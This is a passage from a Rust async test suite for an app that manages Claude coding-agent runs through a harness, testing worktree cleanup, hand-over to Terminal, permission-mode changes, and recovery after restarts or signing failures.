    let (repo, setup, git) = bare_repo_at(Some(fx.home.canonicalize().unwrap()));
    let mut served = Served::idle();
    served.serve_as(script, 4, setup, "claude");
    let rig = on_harness_sharing(fx, &served, &git).await;
    std::fs::remove_dir_all(&rig.clone).unwrap();
    git.run(rig.clone.parent().unwrap(), &["clone", "--quiet", "https://github.com/acme/webshop.git", "webshop"]);
    (repo, served, git, rig)
}

/// The app on `served`, opening runs on its `claude` driver, with the same home and git as the harness of `git`'s
/// temp repo, so what the app asks git is what the harness would find.
async fn on_harness_sharing(fx: crate::inbox::testing::Fixture, served: &Served, git: &Git) -> Rig {
    let direct = Arc::new(Direct { dir: served.dir.clone(), token: served.token.clone() });
    let changed: Arc<dyn Fn(&str) + Send + Sync> = Arc::new(|_| {});
    let reads = Arc::new(crate::agent::agent_tools::HarnessReads(fx.core.clone()));
    let link = Arc::new(Link::start(fx.core.clone(), direct, reads, Arc::new(Notices::default()), changed));
    let env: Vec<(&str, String)> = git.env.iter().map(|(key, value)| (key.as_str(), value.clone())).collect();
    let home = git.home.clone();
    crate::runs::rig::ready_in(fx, &env, move |svc| svc.with_harness(OnHarness { link, provider: "claude".into() }).with_cap(6).with_home(home).with_terminal_grace(std::time::Duration::ZERO)).await
}

impl Git {
    fn worktree(&self, branch: &str) -> std::path::PathBuf {
        self.home.join("Gossamr/agents/acme/webshop+worktrees").join(branch)
    }

    fn run(&self, dir: &std::path::Path, args: &[&str]) {
        let out = std::process::Command::new("git").current_dir(dir).args(args).env_clear().envs(self.env.clone()).output().unwrap();
        assert!(out.status.success(), "git {args:?}");
    }

    /// What git printed, for a command that must work.
    fn run_ok(&self, dir: &std::path::Path, args: &[&str]) -> String {
        let out = std::process::Command::new("git").current_dir(dir).args(args).env_clear().envs(self.env.clone()).output().unwrap();
        assert!(out.status.success(), "git {args:?}");
        String::from_utf8_lossy(&out.stdout).into_owned()
    }
}

#[tokio::test]
async fn clean_up_closes_a_finished_runs_session_and_removes_its_worktree_through_the_harness() {
    let (_repo, _served, git, rig) = shared(FINISHES).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    assert!(crate::runs::cleanup::cleanable(&done), "a finished harness run has its worktree to remove");
    let worktree = git.worktree(&done.spec.name);
    assert!(worktree.is_dir());
    assert_eq!(rig.svc.cleanup(&run.id).await.unwrap(), crate::runs::cleanup::Cleanup::Removed);
    assert!(!worktree.exists(), "the harness removed it");
    let cleaned = rig.get(&run).await;
    assert!(cleaned.worktree_removed_at.is_some() && !crate::runs::cleanup::cleanable(&cleaned));
}

#[tokio::test]
async fn clean_up_of_a_run_with_unpushed_work_is_refused_with_the_harnesss_reason_and_keeps_the_work() {
    let (_repo, setup, git) = bare_repo();
    let mut served = Served::idle();
    served.serve_as(FINISHES, 4, setup, "claude");
    let rig = on_harness_as(&served, "claude", 6).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let worktree = git.worktree(&done.spec.name);
    std::fs::write(worktree.join("FIX"), "fixed\n").unwrap();
    git.run(&worktree, &["add", "FIX"]);
    git.run(&worktree, &["commit", "--quiet", "-m", "the fix"]);
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    assert!(!message.is_empty(), "the harness says why");
    assert!(worktree.join("FIX").is_file(), "the work stays");
    assert!(rig.get(&run).await.worktree_removed_at.is_none());
}

#[tokio::test]
async fn the_move_to_the_harness_stops_each_agent_the_old_path_has_going_once_and_marks_it_interrupted() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let old = |n: u32, state: RunState| {
        let rig = &rig;
        async move {
            let run = rig.fx.core.queue_test_run(rig.spec(n), None).await.unwrap();
            rig.set(&run, |r| {
                r.state = state;
                r.short_id = Some(crate::runs::cli::ShortId::parse(&format!("{n:08x}")).unwrap());
            })
            .await
        }
    };
    let going = old(1, RunState::Working).await;
    let finished = old(2, RunState::Done).await;
    let on_harness = rig.launched(3).await;
    until_state(&rig, &on_harness, RunState::Working).await;
    rig.svc.move_to_harness().await;
    assert_eq!(rig.cli.0.lock().unwrap().stops, vec![going.short_id.clone().unwrap().as_str().to_owned()], "only the agent the old path had going");
    let stopped = rig.get(&going).await;
    assert_eq!((stopped.state, stopped.failure.clone(), stopped.error.as_deref()), (RunState::Failed, Some(crate::domain::RunFailure::Interrupted), Some(INTERRUPTED)));
    assert_eq!(rig.get(&finished).await.state, RunState::Done);
    assert_eq!(rig.get(&on_harness).await.state, RunState::Working);
    assert!(rig.fx.core.harness_moved("claude").await.unwrap());
    rig.set(&going, |r| r.state = RunState::Working).await;
    rig.svc.move_to_harness().await;
    assert_eq!(rig.cli.0.lock().unwrap().stops.len(), 1, "once");
}

const TWO_TURNS: &str = r#"{"prompt": null}
{"say": "First."}
{"end": "done"}
{"prompt": null}
{"say": "Back again."}
{"end": "done"}
{"prompt": null}"#;

#[tokio::test]
async fn a_run_handed_over_to_terminal_takes_your_message_only_once_you_say_you_took_it_back() {
    let served = Served::new(TWO_TURNS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let link = &rig.svc.harness.as_ref().unwrap().link;
    link.call(Op::HandOver { session: done.harness_session.clone().unwrap() }).await.unwrap();
    let handed = until_detail(&rig, &run, crate::runs::consumer::HANDED_OVER).await;
    assert!(handed.handed_over, "the run says so");
    let refused = rig.svc.answer_took_back(&run.id, "Carry on.", false).await.unwrap_err().to_string();
    assert_eq!(refused, crate::runs::message::HANDED_OVER_ASK);
    rig.svc.answer_took_back(&run.id, "Carry on.", true).await.unwrap();
    let back = until_detail(&rig, &run, "Back again.").await;
    assert!(!back.handed_over, "taken back");
    until_state(&rig, &run, RunState::Done).await;
}

#[tokio::test]
async fn attach_refuses_a_run_in_a_turn_since_a_hand_over_would_cut_it_and_drop_its_messages() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::Working).await;
    let refused = rig.svc.attach(&run.id).await.unwrap_err().to_string();
    assert_eq!(refused, HAND_OVER_IN_TURN);
    assert!(rig.opened.0.lock().unwrap().is_empty(), "Terminal did not open");
    let still = rig.get(&run).await;
    assert_eq!((still.state, still.handed_over), (RunState::Working, false));
}

#[tokio::test]
async fn attach_hands_a_finished_run_to_terminal_in_the_worktree_the_harness_made_and_a_take_back_from_there_works() {
    let (_repo, setup, git) = bare_repo();
    let mut served = Served::idle();
    served.serve_as(TWO_TURNS, 4, setup, "claude");
    let rig = on_harness_as(&served, "claude", 6).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    rig.svc.attach(&run.id).await.unwrap();
    let handed = until_detail(&rig, &run, crate::runs::consumer::HANDED_OVER).await;
    assert!(handed.handed_over && !crate::runs::cleanup::cleanable(&handed), "Clean up leaves what Terminal works in");
    let opened = rig.opened.0.lock().unwrap().clone();
    assert_eq!(opened.len(), 1, "Terminal opened once");
    let script = std::fs::read_to_string(&opened[0]).unwrap();
    let (_, follow) = rig.fx.core.session_run(&done.harness_session.clone().unwrap()).await.unwrap().unwrap();
    assert!(script.contains(&format!("--resume {}", follow.provider_session.unwrap())), "{script}");
    assert!(script.contains(&format!("cd '{}'", done.expected_worktree.display())), "in the harness's worktree: {script}");
    assert!(git.worktree(&done.spec.name).is_dir());
    rig.svc.answer_took_back(&run.id, "Carry on.", true).await.unwrap();
    let back = until_detail(&rig, &run, "Back again.").await;
    assert!(!back.handed_over, "taken back after Attach's own hand-over");
}

#[tokio::test]
async fn attach_on_a_run_whose_session_is_closed_marks_it_handed_over_and_clean_up_then_leaves_it() {
    let (_repo, setup, git) = bare_repo();
    let mut served = Served::idle();
    served.serve_as(FINISHES, 4, setup, "claude");
    let rig = on_harness_as(&served, "claude", 6).await;
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::Done).await;
    let stopped = rig.get(&run).await;
    let session = stopped.harness_session.clone().unwrap();
    // Closed by another client, as a run stopped elsewhere is.
    served.client().await.call(Op::Close { session: session.clone() }).await.unwrap();
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed {
            applied.changed().await.unwrap();
        }
    })
    .await
    .unwrap();
    rig.svc.attach(&run.id).await.unwrap();
    let handed = rig.get(&run).await;
    assert!(handed.handed_over, "marked, though its session was already closed");
    assert!(sessions(&served).await.iter().any(|row| row["id"] == session.as_str()), "listed");
    let refused = rig.svc.cleanup(&run.id).await.unwrap_err().to_string();
    assert_eq!(refused, crate::runs::cleanup::HANDED_OVER_CLEANUP);
    assert!(git.worktree(&stopped.spec.name).is_dir(), "the worktree Terminal resumes in stays");
}

#[tokio::test]
async fn the_move_is_safe_to_run_again_after_a_crash_between_the_stop_and_its_marker() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let run = rig.fx.core.queue_test_run(rig.spec(1), None).await.unwrap();
    let going = rig
        .set(&run, |r| {
            r.state = RunState::Working;
            r.short_id = Some(crate::runs::cli::ShortId::parse("00000001").unwrap());
        })
        .await;
    rig.svc.move_to_harness().await;
    // As if the app had quit after the stop and before it stored the run and the marker.
    rig.set(&going, |r| {
        r.state = RunState::Working;
        r.failure = None;
    }).await;
    rusqlite::Connection::open(rig.fx.dir.join("app.sqlite")).unwrap().execute("DELETE FROM harness_move", []).unwrap();
    rig.svc.move_to_harness().await;
    let after = rig.get(&going).await;
    assert_eq!((after.state, after.failure), (RunState::Failed, Some(crate::domain::RunFailure::Interrupted)));
    assert!(rig.fx.core.harness_moved("claude").await.unwrap(), "done the second time");
    assert_eq!(rig.cli.0.lock().unwrap().stops.len(), 2, "a second stop of a stopped agent harms nothing");
}

const BUILDS: &str = r#"{"prompt": null}
{"say": "Starting a long build."}
{"sleep": 600000}
{"end": "done"}
{"prompt": null}"#;


const TALKS: &str = r#"{"prompt": null}
{"say": "First."}
{"end": "done"}
{"prompt": null}
{"say": "Second."}
{"end": "done"}
{"prompt": null}
{"say": "Third."}
{"end": "done"}
{"prompt": null}"#;

/// What the harness keeps for the run's session, and what the run says it asked for.
async fn modes(served: &Served, rig: &Rig, run: &Run) -> (serde_json::Value, Option<AgentPermissions>) {
    let session = rig.get(run).await.harness_session.expect("opened on the harness");
    let listed = sessions(served).await.into_iter().find(|row| row["id"] == session.as_str()).expect("listed");
    (listed["permissions"].clone(), rig.get(run).await.agent_permissions)
}

fn choose(rig: &Rig, permissions: AgentPermissions) {
    rig.svc.set_settings(crate::config::AgentSettings { permissions, ..rig.svc.settings() }).unwrap();
}

#[tokio::test]
async fn a_message_after_settings_change_takes_the_new_choice_to_an_agent_already_started_both_ways() {
    let served = Served::new(TALKS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_detail(&rig, &run, "First.").await;
    assert_eq!(modes(&served, &rig, &run).await, (serde_json::json!("auto"), Some(AgentPermissions::Auto)));
    choose(&rig, AgentPermissions::Ask);
    rig.svc.message_agent(&run.id, "Undo that.", crate::domain::Actor::Person).await.unwrap();
    until_detail(&rig, &run, "Second.").await;
    assert_eq!(modes(&served, &rig, &run).await, (serde_json::json!("ask"), Some(AgentPermissions::Ask)), "Ask reached the agent started in Auto");
    choose(&rig, AgentPermissions::Auto);
    rig.svc.message_agent(&run.id, "Go on.", crate::domain::Actor::Person).await.unwrap();
    until_detail(&rig, &run, "Third.").await;
    assert_eq!(modes(&served, &rig, &run).await, (serde_json::json!("auto"), Some(AgentPermissions::Auto)), "and back");
}

#[tokio::test]
async fn after_a_harness_restart_a_cut_run_carries_on_and_one_carried_on_three_times_waits_for_you() {
    let mut served = Served::new(BUILDS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_detail(&rig, &run, "Starting a long build.").await;
    served.shut_down().await;
    served.serve_again(4).await;
    let cut = until_detail(&rig, &run, crate::runs::consumer::CUT).await;
    assert_eq!(cut.state, RunState::Stopped);
    let session = cut.harness_session.clone().unwrap();
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    rig.svc.carry_on_after_restart().await;
    let resumed = tokio::time::timeout(WAIT, async {
        loop {
            let rows = rig.fx.core.run_events(&run.id).await.unwrap();
            if rows.iter().any(|e| e.text == "Resumed") && rows.iter().any(|e| e.text == "Carried on after the harness restarted") {
                return rows;
            }
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("the carry on was sent");
    assert!(resumed.iter().any(|e| e.text == "Resumed") && resumed.iter().any(|e| e.text == "Carried on after the harness restarted"));
    assert!(!resumed.iter().any(|e| e.text == "Message sent"), "Gossamr's own carry on is no message of yours");
    let mut client = served.client().await;
    let events: Vec<Event> = serde_json::from_value(client.call(Op::Events { session: session.clone(), after: 0 }).await.unwrap()["events"].clone()).unwrap();
    assert!(events.iter().any(|e| e.body == Body::Prompted { text: CARRY_ON.into() }), "the carry on reached the agent");
    let (_, follow) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    assert_eq!(follow.carry_ons, 1);
    // As a third cut in a row leaves the run but for the fail the fold gives it, so only the count keeps it waiting.
    rig.fx.core.apply_session(&session, |run, f| {
        run.state = RunState::Stopped;
        f.carry_ons = CARRY_ONS;
        f.cut = Some(crate::runs::consumer::CUT.into());
        f.closed = true;
        Vec::new()
    }).await.unwrap();
    let rows = rig.fx.core.run_events(&run.id).await.unwrap().len();
    rig.svc.carry_on_after_restart().await;
    let (_, follow) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    assert_eq!((follow.carry_ons, rig.fx.core.run_events(&run.id).await.unwrap().len()), (CARRY_ONS, rows), "past three in a row it waits for you");
}

/// Waits until the harness keeps `want` for the run's session and the run says so.
async fn until_mode(served: &Served, rig: &Rig, run: &Run, want: AgentPermissions) {
    let word = serde_json::to_value(want).unwrap();
    tokio::time::timeout(WAIT, async {
        while modes(served, rig, run).await != (word.clone(), Some(want)) {
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
    })
    .await
    .unwrap_or_else(|_| panic!("the session did not take {want:?}"));
}

#[tokio::test]
async fn a_change_of_settings_reaches_an_agent_in_the_middle_of_its_turn_with_no_message_and_its_timeline_says_so() {
    let served = Served::new(BUILDS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_detail(&rig, &run, "Starting a long build.").await;
    assert_eq!(rig.get(&run).await.state, RunState::Working, "still in its turn");
    choose(&rig, AgentPermissions::Ask);
    until_mode(&served, &rig, &run, AgentPermissions::Ask).await;
    choose(&rig, AgentPermissions::Auto);
    until_mode(&served, &rig, &run, AgentPermissions::Auto).await;
    let rows: Vec<String> = rig.fx.core.run_events(&run.id).await.unwrap().into_iter().map(|e| e.text).collect();
    let said: Vec<&String> = rows.iter().filter(|text| text.starts_with("Permissions are now")).collect();
    assert_eq!(said, [crate::runs::link::NOW_ASK, crate::runs::link::NOW_AUTO], "one line per change, none for the start: {rows:?}");
    assert!(!rows.iter().any(|text| text == "Message sent"), "no message went with it");
}

#[tokio::test]
async fn a_change_of_settings_moves_a_finished_runs_open_session_with_no_line_on_its_timeline() {
    let served = Served::new(FINISHES, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::Done).await;
    choose(&rig, AgentPermissions::Ask);
    until_mode(&served, &rig, &run, AgentPermissions::Ask).await;
    let rows = rig.fx.core.run_events(&run.id).await.unwrap();
    assert!(!rows.iter().any(|row| row.text.starts_with("Permissions are now")), "a run that is done says nothing: {:?}", rows.iter().map(|r| &r.text).collect::<Vec<_>>());
}

#[tokio::test]
async fn a_finished_run_that_wakes_in_a_mode_chosen_while_it_was_done_says_so_then() {
    let served = Served::new(TALKS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_detail(&rig, &run, "First.").await;
    until_state(&rig, &run, RunState::Done).await;
    choose(&rig, AgentPermissions::Ask);
    until_mode(&served, &rig, &run, AgentPermissions::Ask).await;
    let said = |rows: Vec<crate::domain::RunEvent>| rows.into_iter().filter(|row| row.text.starts_with("Permissions are now")).map(|row| row.text).collect::<Vec<_>>();
    assert_eq!(said(rig.fx.core.run_events(&run.id).await.unwrap()), Vec::<String>::new(), "nothing while it is done");
    rig.svc.message_agent(&run.id, "Go on.", crate::domain::Actor::Person).await.unwrap();
    until_detail(&rig, &run, "Second.").await;
    assert_eq!(said(rig.fx.core.run_events(&run.id).await.unwrap()), [crate::runs::link::NOW_ASK], "said once, as it wakes");
}

#[tokio::test]
async fn a_carry_on_after_a_harness_restart_starts_the_agent_in_the_mode_chosen_since() {
    let mut served = Served::new(BUILDS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_detail(&rig, &run, "Starting a long build.").await;
    assert_eq!(modes(&served, &rig, &run).await.0, "auto");
    choose(&rig, AgentPermissions::Ask);
    served.shut_down().await;
    served.serve_again(4).await;
    until_detail(&rig, &run, crate::runs::consumer::CUT).await;
    rig.svc.carry_on_after_restart().await;
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.run_events(&run.id).await.unwrap().iter().any(|e| e.text == "Carried on after the harness restarted") {
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("the carry on was sent");
    assert_eq!(modes(&served, &rig, &run).await, (serde_json::json!("ask"), Some(AgentPermissions::Ask)));
}

#[tokio::test]
async fn a_run_the_app_stopped_or_one_whose_question_is_open_is_not_carried_on() {
    let mut served = Served::new(ASKS, 4);
    let rig = on_harness(&served).await;
    let asking = rig.launched(1).await;
    until_state(&rig, &asking, RunState::NeedsAnswer).await;
    let stopped = rig.launched(2).await;
    until_state(&rig, &stopped, RunState::NeedsAnswer).await;
    rig.svc.stop(&stopped.id).await.unwrap();
    until_state(&rig, &stopped, RunState::Stopped).await;
    served.shut_down().await;
    served.serve_again(4).await;
    let (_, follow) = rig.fx.core.session_run(&rig.get(&asking).await.harness_session.unwrap()).await.unwrap().unwrap();
    assert!(follow.question.is_some());
    // Each as a cut run would be but for the one thing that keeps it from carrying on.
    for (run, question, ended) in [(&asking, true, false), (&stopped, false, true)] {
        rig.set(run, |r| r.state = RunState::Stopped).await;
        let session = rig.get(run).await.harness_session.unwrap();
        rig.fx.core.apply_session(&session, |_, f| {
            (f.cut, f.closed, f.ended) = (Some(crate::runs::consumer::CUT.into()), true, ended);
            if !question {
                f.question = None;
            }
            Vec::new()
        }).await.unwrap();
    }
    rig.svc.carry_on_after_restart().await;
    for run in [&asking, &stopped] {
        let (_, follow) = rig.fx.core.session_run(&rig.get(run).await.harness_session.unwrap()).await.unwrap().unwrap();
        assert_eq!(follow.carry_ons, 0, "{}", run.id);
        let asked = rig.fx.core.run_events(&run.id).await.unwrap().iter().any(|e| e.text.contains("arried on"));
        assert!(!asked, "{}: the app did not even ask the harness", run.id);
    }
}

#[tokio::test]
async fn the_move_ends_the_question_an_old_run_waited_on_and_says_so() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let run = rig.fx.core.queue_test_run(rig.spec(1), None).await.unwrap();
    let waiting = rig
        .set(&run, |r| {
            r.state = RunState::NeedsAnswer;
            r.short_id = Some(crate::runs::cli::ShortId::parse("00000001").unwrap());
            r.needs = Some("Which database?".into());
            r.asking = true;
        })
        .await;
    let _held = rig.fx.core.asks().open(&waiting.id, "Which database?").unwrap();
    rig.svc.move_to_harness().await;
    let after = rig.get(&waiting).await;
    assert_eq!((after.state, after.needs, after.asking), (RunState::Failed, None, false));
    assert!(rig.fx.core.asks().question(&waiting.id).is_none(), "the held ask is cancelled");
    let rows = rig.fx.core.run_events(&waiting.id).await.unwrap();
    assert_eq!(rows.last().map(|row| row.text.as_str()), Some(INTERRUPTED_ASKING));
    assert_eq!(after.error.as_deref(), Some(INTERRUPTED_BEFORE_ANSWER), "the run sheet says the answer is gone, and what to do");
}

const SIGNING_REFUSED: &str = r#"{"prompt": null}
{"tool": {"id": "t1", "name": "Bash", "input": {"command": "git commit -m 'Fix the cart'"}}}
{"tool_result": {"id": "t1", "output": "error: 1Password: Could not connect to socket. Is the agent running?\n\nfatal: failed to write commit object", "error": true}}
{"end": "done"}
{"prompt": null}
{"say": "Committed."}
{"end": "done"}
{"prompt": null}"#;

#[tokio::test]
async fn a_run_whose_commit_the_signing_agent_refused_takes_the_message_its_text_asks_for_and_works_again() {
    let served = Served::new(SIGNING_REFUSED, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let failed = until_state(&rig, &run, RunState::Failed).await;
    assert_eq!(failed.error.as_deref(), Some(crate::runs::consumer::SIGNING_NEEDS_YOU));
    assert!(crate::runs::consumer::SIGNING_NEEDS_YOU.contains("message the agent to commit again"));
    // What the text says, once the signing agent is unlocked.
    let (_, delivery) = rig.svc.message_agent(&run.id, "Commit again.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Queued);
    let done = until_state(&rig, &run, RunState::Done).await;
    assert_eq!((done.error, done.failure, done.last_detail.as_deref()), (None, None, Some("Committed.")));
}

#[tokio::test]
async fn a_message_to_a_finished_run_whose_agent_the_harness_lost_is_refused_in_plain_words_and_the_run_stays_done() {
    let served = Served::new(FINISHES, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::Done).await;
    let session = rig.get(&run).await.harness_session.unwrap();
    served.client().await.call(Op::Close { session: session.clone() }).await.unwrap();
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed {
            applied.changed().await.unwrap();
        }
    })
    .await
    .unwrap();
    // As if the harness had been killed after the turn ended: the app never read the close.
    rig.fx.core.apply_session(&session, |_, follow| {
        follow.closed = false;
        Vec::new()
    }).await.unwrap();
    let refused = rig.svc.message_agent(&run.id, "One more thing.", crate::domain::Actor::Person).await.unwrap_err().to_string();
    assert_eq!(refused, crate::runs::link::NOT_RUNNING);
    let after = rig.get(&run).await;
    assert_eq!((after.state, after.last_detail.as_deref() == Some(crate::runs::consumer::AGENT_LOST)), (RunState::Done, false));
}

#[tokio::test]
async fn a_harness_run_is_not_held_back_by_claudes_trust_question_which_its_print_mode_never_asks() {
    let served = Served::new(FINISHES, 4);
    let fx = fixture_watching(&["acme/webshop"]).await;
    let home = fx.home.canonicalize().unwrap();
    let direct = Arc::new(Direct { dir: served.dir.clone(), token: served.token.clone() });
    let changed: Arc<dyn Fn(&str) + Send + Sync> = Arc::new(|_| {});
    let reads = Arc::new(crate::agent::agent_tools::HarnessReads(fx.core.clone()));
    let link = Arc::new(Link::start(fx.core.clone(), direct, reads, Arc::new(Notices::default()), changed));
    let rig = crate::runs::rig::ready_in(fx, &[("HOME", home.to_string_lossy().into_owned())], |svc| svc.with_harness(OnHarness { link, provider: "mock".into() })).await;
    // The temp home's Claude settings say the clone was never trusted, which the old path refuses.
    let projects = serde_json::json!({ "projects": { rig.clone.to_string_lossy(): { "hasTrustDialogAccepted": false } } });
    std::fs::write(home.join(".claude.json"), projects.to_string()).unwrap();
    std::fs::create_dir_all(home.join(".claude")).unwrap();
    rig.cli.with(|s| s.config_dir = home.join(".claude"));
    let run = rig.launched(1).await;
    let opened = rig.get(&run).await;
    assert!(opened.harness_session.is_some() && opened.failure.is_none(), "{:?}", opened.error);
}

#[tokio::test]
async fn a_run_whose_open_kept_no_branch_has_the_harnesss_at_the_next_connect_whether_its_session_is_idle_closed_or_lost() {
    let (_repo, setup) = on_a_bare_repo();
    let mut served = Served::idle();
    served.serve_as(FINISHES, 4, setup, "claude");
    let rig = on_harness_as(&served, "claude", 6).await;
    // The first must still be idle once the third has finished, and the test closes the others itself.
    rig.svc.harness.as_ref().unwrap().link.rest_after(None);
    let mut runs = Vec::new();
    for n in 1..=3 {
        let run = rig.launched(n).await;
        runs.push(until_state(&rig, &run, RunState::Done).await);
    }
    let kept: Vec<(String, std::path::PathBuf)> = runs.iter().map(|run| (run.branch.clone().unwrap(), run.expected_worktree.clone())).collect();
    let session = |n: usize| runs[n].harness_session.clone().unwrap();
    // The second closed, so it is followed no more; the third closed too, though the app reads it mid-turn, as when
    // the harness that ran it was killed.
    for n in [1, 2] {
        served.client().await.call(Op::Close { session: session(n) }).await.unwrap();
        let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
        tokio::time::timeout(WAIT, async {
            while !rig.fx.core.session_run(&session(n)).await.unwrap().unwrap().1.closed {
                applied.changed().await.unwrap();
            }
        })
        .await
        .unwrap();
    }
    for n in 0..3 {
        // As if the listing after the brief had failed, or the app had quit before it.
        rig.fx.core.apply_session(&session(n), move |run, follow| {
            run.branch = None;
            run.expected_worktree = std::path::PathBuf::from("/elsewhere");
            if n == 2 {
                (follow.closed, follow.in_turn) = (false, true);
            }
            Vec::new()
        }).await.unwrap();
    }
    // The app again: a new link, whose connect reads the listing.
    let direct = Arc::new(Direct { dir: served.dir.clone(), token: served.token.clone() });
    let changed: Arc<dyn Fn(&str) + Send + Sync> = Arc::new(|_| {});
    let reads = Arc::new(crate::agent::agent_tools::HarnessReads(rig.fx.core.clone()));
    let again = Link::start(rig.fx.core.clone(), direct, reads, Arc::new(Notices::default()), changed);
    let mut applied = again.applied();
    let filled = tokio::time::timeout(WAIT, async {
        loop {
            let mut now = Vec::new();
            for run in &runs {
                now.push(rig.get(run).await);
            }
            if now.iter().all(|run| run.branch.is_some()) && now[2].state == RunState::Stopped {
                return now;
            }
            let _ = tokio::time::timeout(std::time::Duration::from_millis(50), applied.changed()).await;
        }
    })
    .await
    .expect("the connect filled every branch in, and cut the lost turn");
    for (run, (branch, worktree)) in filled.iter().zip(&kept) {
        assert_eq!((run.branch.as_ref(), &run.expected_worktree), (Some(branch), worktree), "{}", run.id);
    }
}

#[tokio::test]
async fn delete_keeps_a_harness_runs_session_on_record_while_its_worktree_stays_and_drops_it_once_removed() {
    let (_repo, _served, _git, rig) = shared(FINISHES).await;
    let kept = rig.launched(1).await;
    let removed = rig.launched(2).await;
    for run in [&kept, &removed] {
        until_state(&rig, run, RunState::Done).await;
    }
    assert_eq!(rig.svc.cleanup(&removed.id).await.unwrap(), crate::runs::cleanup::Cleanup::Removed);
    rig.svc.archive(&[kept.id.clone(), removed.id.clone()]).await.unwrap();
    rig.svc.delete(&kept.id, false).await.unwrap();
    rig.svc.delete(&removed.id, false).await.unwrap();
    let rows = |id: &str| -> i64 { rusqlite::Connection::open(rig.fx.dir.join("app.sqlite")).unwrap().query_row("SELECT count(*) FROM run_sessions WHERE run_id = ?1", [id], |r| r.get(0)).unwrap() };
    assert_eq!((rows(&kept.id), rows(&removed.id)), (1, 0), "the only record of a worktree that stays is kept");
}

#[tokio::test]
async fn a_clean_up_git_would_refuse_is_refused_before_the_session_is_closed_so_the_agent_still_takes_a_message() {
    let fx = fixture_watching(&["acme/webshop"]).await;
    let (_repo, setup, git) = bare_repo_at(Some(fx.home.canonicalize().unwrap()));
    let mut served = Served::idle();
    served.serve_as(TWO_TURNS, 4, setup, "claude");
    let rig = on_harness_sharing(fx, &served, &git).await;
    // A real clone where the rig made its stand-in, for the app's git and the harness's to share.
    std::fs::remove_dir_all(&rig.clone).unwrap();
    git.run(rig.clone.parent().unwrap(), &["clone", "--quiet", "https://github.com/acme/webshop.git", "webshop"]);
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let worktree = git.worktree(&done.spec.name);
    std::fs::write(worktree.join("FIX"), "fixed\n").unwrap();
    git.run(&worktree, &["add", "FIX"]);
    git.run(&worktree, &["commit", "--quiet", "-m", "the fix"]);
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    assert!(message.starts_with("Nothing was removed: the branch"), "git's reason, as a sentence: {message}");
    let session = done.harness_session.clone().unwrap();
    assert!(!rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed, "the session was not closed");
    let (_, delivery) = rig.svc.message_agent(&run.id, "Push your branch.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Queued);
    until_detail(&rig, &run, "Back again.").await;
    assert!(worktree.join("FIX").is_file(), "the work stays");
}

/// A run of the old path in `state`, with its `claude --bg` short id.
async fn old_path(rig: &Rig, n: u32, state: RunState) -> Run {
    let run = rig.fx.core.queue_test_run(rig.spec(n), None).await.unwrap();
    rig.set(&run, |r| {
        r.state = state;
        r.short_id = Some(crate::runs::cli::ShortId::parse(&format!("{n:08x}")).unwrap());
    })
    .await
}

#[tokio::test]
async fn a_run_that_ends_while_the_move_waits_for_a_launch_is_left_as_it_ended() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = Arc::new(on_harness(&served).await);
    let going = old_path(&rig, 1, RunState::Working).await;
    let held = rig.svc.launching.clone().lock_owned().await;
    let moving = tokio::spawn({
        let rig = rig.clone();
        async move { rig.svc.move_to_harness().await }
    });
    tokio::task::yield_now().await;
    rig.set(&going, |r| r.state = RunState::Done).await;
    drop(held);
    moving.await.unwrap();
    assert_eq!((rig.get(&going).await.state, rig.cli.0.lock().unwrap().stops.len()), (RunState::Done, 0), "not stopped, not marked interrupted");
    assert!(rig.fx.core.harness_moved("claude").await.unwrap());
}

#[tokio::test]
async fn the_move_is_done_only_once_every_agent_is_stopped_and_a_job_claude_no_longer_has_counts_as_stopped() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let going = old_path(&rig, 1, RunState::Working).await;
    rig.cli.with(|s| s.stop_fails = true);
